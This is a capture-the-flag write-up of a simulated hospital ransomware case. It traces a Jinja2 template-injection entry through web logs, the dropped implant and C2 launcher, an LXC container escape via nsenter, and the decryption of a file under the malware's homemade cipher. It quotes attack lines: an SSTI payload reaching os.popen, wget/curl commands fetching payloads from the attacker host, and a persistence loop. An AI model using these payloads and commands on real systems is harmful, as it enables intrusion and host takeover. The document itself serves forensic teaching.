# Ransom Me

| | |
|---|---|
| Event | HackerLab 2026, qualifiers |
| Category | forensics (and one misc) |
| Challenges | 7, from Dead Air (50 points, 59 solves) to The Ashen Seal (100 points, 52 solves) |
| Flags | `HLB2026{...}` |

> L'Hopital Central de Tervalis a déclenché son plan d'urgence cyber a 17h45 aujourd'hui. Cinq plateformes medicales chiffrées.

A ransomware incident at the Tervalis hospital (HCT). We get a year of web server logs from the five hospital platforms, and an SSH key to an investigation account on the compromised server. Three questions are answered from the logs, three from the server, and the last one from the ransomware binary itself.

| Question | Challenge | Section |
|---|---|---|
| 1. acknowledge the briefing | Dead Air | [The briefing](#1-the-briefing) |
| 2. attacker's IP and first appearance | Breadcrumbs | [The attacker](#3-which-attacker) |
| 3. entry point | Needle | [The entry point](#4-the-entry-point) |
| 4. persistent binary | Under the Skin | [On the host](#6-what-was-dropped) |
| 5. C2 domain | Phone Home | [The C2](#7-the-c2-domain) |
| 6. container escape | Loose Cage | [The escape](#8-the-container-escape) |
| 7. decrypt a file | The Ashen Seal | [Decrypting](#9-the-ashen-seal-decrypting-a-file) |

The IP addresses in the logs are in documentation ranges, except the investigation server, written `<host>` below.

## 1. The briefing

The first challenge is the mission order. It ends with a line of Morse code:

```text
-- .. ... ... .---- --- -. ..--.- .- -.-. -.-. ...-- .--. - . -..
```

Decoded, it's the acknowledgement the order asks for ("Accusez réception"), in leetspeak, and that's the flag.

## 2. One day out of a year

The archive `hctp-logs-backup` holds five access logs, 66,992 lines from August 2025 to August 2026. The format is Apache's combined log plus one extra field at the end: the **body of POST requests**. Legitimate users' passwords are masked as `***`, but the attacker's payloads are logged as sent. That field carries the whole case.

We merged the five files, with the platform name as the first column:

```bash
D=hctp-logs-backup
for f in bloc portail rh transfusion usager; do
  sed "s|^|$f |" $D/$f-access.log
done > all.log
```

Then, before reading any payload, we counted requests per day:

```bash
awk '{print substr($5,2,11)}' all.log | sort | uniq -c | sort -rn | head -3
```

```text
1281 16/Aug/2026
 328 27/Jan/2026
 326 22/Jun/2026
```

The median day has 215 requests. 16 August has 1,281, from only nine addresses: one internal address doing generated background browsing (709 requests), the local health check, and seven addresses in `203.0.113.0/24`.

## 3. Which attacker?

Seven hostile addresses, and Breadcrumbs asks for one. At 15:58:58, six of them start a synchronised scan: `/admin`, `/.env`, `/wp-login.php`, SQL injection, XSS, with user agents like `nikto/2.1.6` and `dirbuster 1.0`. It's deliberate noise. Three numbers separate the real operator:

| | `203.0.113.42` | the six others |
|---|---|---|
| requests | 211 | 48 to 72 |
| HTTP 500 | 47 of the 51 in the whole year | 0 or 1 each |
| last request | 16:29:56 | between 16:03:37 and 16:03:48 |

After 16:03, the six decoys stop. `203.0.113.42` keeps going for 26 more minutes, and those minutes are the actual compromise.

There's a trap. The first hostile requests of the day come earlier, at 14:34, from two of the decoys. One of them even tests the vulnerable form with `{{7*7}}`:

```text
usager 203.0.113.17 - - [16/Aug/2026:14:34:35 +0000] "POST /espace-usager/reclamation HTTP/1.1" 200 3324 "-" "Mozilla/5.0 ..." "nom=Test&email=test@test.tv&sujet=Test&message={{7*7}}"
```

It never follows up. The question asks for the attacker who got in, so we took the first line of `203.0.113.42`:

```text
portail 203.0.113.42 - - [16/Aug/2026:15:58:59 +0000] "GET /console HTTP/1.1" 404 207 "-" "curl/8.20.0" "-"
```

The flag is that address and timestamp, in the format `IP_DD/Mon/YYYY:HH:MM:SS`.

## 4. The entry point

The operator sent the template probe `{{7*7}}` to four forms. Three answered with a `302` redirect. One answered `200`: `POST /espace-usager/reclamation`, the patients' complaint form. 162 of the operator's 211 requests target it.

The logs don't contain the responses, only their **size**. That's enough to see what the server did. Same form, same field, different payloads:

| `message` | Bytes | Reading |
|---|---|---|
| `${7*7}` | 3346 | not evaluated |
| `#{7*7}` | 3346 | not evaluated |
| `{{7*7}}` | 3342 | evaluated |
| `{{config.items()}}` | 4837 | Flask config printed |
| `{{cycler.__init__.__globals__.os.popen("mount").read()}}` | 5337 | command output |

`{{7*7}}` is one character longer than `${7*7}`, but its response is 4 bytes shorter: the 7 characters were replaced by the 2 characters `49`. The server evaluates Jinja2 templates in the message, a **server-side template injection** (SSTI). `{{config.items()}}` confirms Flask. At 16:03:05 comes the first command execution, through `cycler.__init__.__globals__.os`, a classic path from a Jinja2 object to Python's `os` module.

Needle's answer is the method and route: `POST /espace-usager/reclamation`.

## 5. The 47 errors were the attacker's own fault

Why did the operator get 47 HTTP 500 errors? We extracted the 151 `popen()` commands from the POST bodies and compared them with their status:

```bash
grep ' 203\.0\.113\.42 ' all.log | grep -F 'popen' | perl -ne '
  if(/\[[^:]*:(\d\d:\d\d:\d\d)[^]]*\] "\S+ \S+[^"]*" (\d+) (\d+) .*popen\(\\x22(.*?)\\x22\)\.read/){
    print "$1 $2 $3 $4\n"
  }' | sort -s -k1,1 > cmds.txt

awk '{st=$2; $1="";$2="";$3=""; print st, (index($0,"&")>0 ? "AMP" : "noamp")}' cmds.txt |
  sort | uniq -c
```

```text
104 200 noamp
 47 500 AMP
```

Every command containing `&` failed, every other one worked. A form body is `key=value&key=value`. A raw `&` in a command (`2>&1`, `&&`) ends the `message` field early, Jinja2 receives an unclosed `{{`, and the template crashes.

This changes how the timeline reads. Between 16:24 and 16:27, the operator tried mounting the host disk, `mknod`, LVM, base64 wrappers. All of them failed, and so did a first `nsenter` at 16:25:42, because each one ended with `2>&1`. The same `nsenter` without redirection worked at 16:29:32.

One more size helped: 3,338 bytes is the page when a command prints nothing. So `ls -la /mnt/hostfs/home/` at 3,338 bytes means the mount never happened, and `nsenter ... -- whoami` at 3,343 bytes means 5 bytes of output: `root\n`.

## 6. What was dropped

From 16:29:34, every command starts with `nsenter --target 1 --mount --uts --ipc --net --pid --`, so it runs in the host's namespaces, as root on the host:

```bash
mkdir -p /usr/lib/sysmond
ls -la /etc/systemd/system/
wget -q http://203.0.113.42:8443/launcher.sh -O /tmp/.launcher.sh
curl -s http://203.0.113.42:8443/svc_update -o /tmp/.svc_update
chmod +x /tmp/.svc_update /tmp/.launcher.sh
cp /tmp/.svc_update  /usr/lib/sysmond/.sysmond.bin
cp /tmp/.launcher.sh /usr/lib/sysmond/run.sh
```

The `/tmp` copies are staging. The binary that stays is `/usr/lib/sysmond/.sysmond.bin`, next to its launcher `run.sh`. The name imitates a system monitoring daemon, and the leading dot hides it from a plain `ls`. That path is the Under the Skin flag.

## 7. The C2 domain

The logs have no domain for the C2: we searched every domain-shaped token, every URL and every long base64 string. That's expected, since access logs only record **incoming** requests, and the implant's beacon goes **out**. So we used the SSH key (the server only accepts interactive sessions, hence `-t`):

```bash
chmod 600 id_analyst/id_analyst
ssh -t -i id_analyst/id_analyst analyst@<host>
```

The launcher has the answer in clear text:

```bash
#!/bin/bash
C2_HOST="sync.324fr2abv9984.xyz"
C2_PORT=9090
SELF_DIR="$(cd "$(dirname "$0")" && pwd)"
BACKUP="$SELF_DIR/.sysmond.bin"
RUNTIME="/tmp/.systemd-private-e23f8a1d2c4b/cgroup/memory/system.slice/.update-helper"
PNAME="sysmond"

while true; do
    ...
    if ! pgrep -x "$PNAME" > /dev/null 2>&1; then
        "$RUNTIME" "$C2_HOST" "$C2_PORT" &
        disown
    fi
    sleep 60
done
```

Every 60 seconds, if the implant isn't running, it copies it to a path that looks like a systemd folder and starts it with the C2 as arguments. The binary itself contains no domain: it reads the host and port from `argv`. Phone Home's answer is `sync.324fr2abv9984.xyz`.

## 8. The container escape

The vulnerable app runs in an LXC container, `hct-usager`. Its config on the host, `/var/lib/lxc/hct-usager/config`, ends with:

```text
# Misconfig : conteneur privilégié, pas de confinement
lxc.apparmor.profile = unconfined
lxc.seccomp.profile =
lxc.cgroup2.devices.allow = a
```

These lines override the safer `lxc.apparmor.profile = generated` set earlier in the file: no AppArmor, an empty seccomp profile, and access to every device. The container is privileged, so root inside can use `nsenter` to join the namespaces of the host's PID 1. Loose Cage asks for `parametre=valeur`: the line that disables AppArmor, `lxc.apparmor.profile=unconfined`.

## 9. The Ashen Seal: decrypting a file

> Un second serveur de l'HCT vient de tomber. Même malware, meme signature.

This task gives a 48-byte `secret.enc` from another server, with the infection ID and the 32-byte seed the malware drew from `/dev/urandom`. The values are regenerated for each download.

We ran the binary only in a sandbox without network (`bwrap --unshare-net --unshare-pid`, one writable scratch folder).

**The missing key input.** The key function at `0x404120` mixes three things: a 32-byte `secret`, a label (`encrypt` or `flag`), and the seed. The `secret` isn't in the binary: it comes from the C2's answer. The domain resolved through the challenge VPN, so we asked it, as the implant would:

```bash
curl -s -X POST http://sync.324fr2abv9984.xyz/api/b09410f1c1d4fc58/beacon \
  --data 'id=<infection id>&seed=<seed>&hn=vitalis-srv&u=vitalis-user&os=linux'
```

```json
{"interval":30,"secret":"37bf2b01…","status":"active","tasks":[{"arg":"","op":"nop","tid":"0"}]}
```

**Let the binary derive the key.** Instead of rewriting the key derivation, we called it in `gdb`, after writing the secret, the seed and the label in memory:

```text
break *0x401a6f
call ((void(*)(char*,char*,char*))0x404120)(scratch, label, out)
x/16xb out
```

The breakpoint matters. At the start of `main` (`0x4017c0`) it's too early: the cipher's tables aren't built yet, every block encrypts to the same value, and the output looks like a broken ECB mode. `0x401a6f` is after the tables and before the `/dev/urandom` read.

**Use the malware as an oracle.** The function at `0x403e00` encrypts a folder with a given key. Feeding it known files gave us plaintext and ciphertext pairs under the right key. Sizes showed PKCS#7 padding (48 bytes in gives 64 out), so our 48-byte file hides 33 to 47 bytes.

**The cipher.** It's homemade. Tables come from a xorshift32 generator seeded with `0x4C594E58`, ASCII `LYNX`. Each 16-byte block goes through four rounds of substitution, permutation, a running sum, a keystream XOR and a 128-bit rotation, and blocks are chained like CBC with `IV = SHA-256(key)[:16]`. Three details broke our first reimplementation, and each one showed up as soon as we compared with the oracle:

- each round uses a different byte of the round constant `K0[r]`, not always `K0[0]`;
- the key is read shifted by `3*r` bytes each round;
- the rotation loop runs `(K0[r] % 7) + 1` times.

With those fixed, decryption gives a readable result ending in seven `0x07` bytes, valid padding:

```text
484c42323032367b…7d 07070707070707
```

`48 4c 42 32 30 32 36 7b` is `HLB2026{`: the plaintext is the flag.
